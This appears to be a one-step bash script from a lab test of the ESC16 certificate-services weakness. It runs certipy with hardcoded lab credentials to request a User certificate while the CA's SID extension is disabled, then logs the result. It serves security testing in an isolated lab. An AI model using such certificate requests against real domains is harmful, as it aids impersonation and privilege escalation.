#!/bin/bash
# 32a-707.sh - ESC16 A side: User certificate while .25.2 is in DisableExtensionList.
set -u
export PATH=$HOME/.local/bin:$HOME/cep/bin:$PATH; unset KRB5CCNAME
D=10.0.0.10; T=10.0.0.11
A=(-u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip $D -ns $D)
certipy req "${A[@]}" -target $T -ca LAB-CA01-CA -template User -out esc16-list-on 2>&1 | tee esc16-list-on-req.txt
echo "RESULT: ROW32A_DONE"
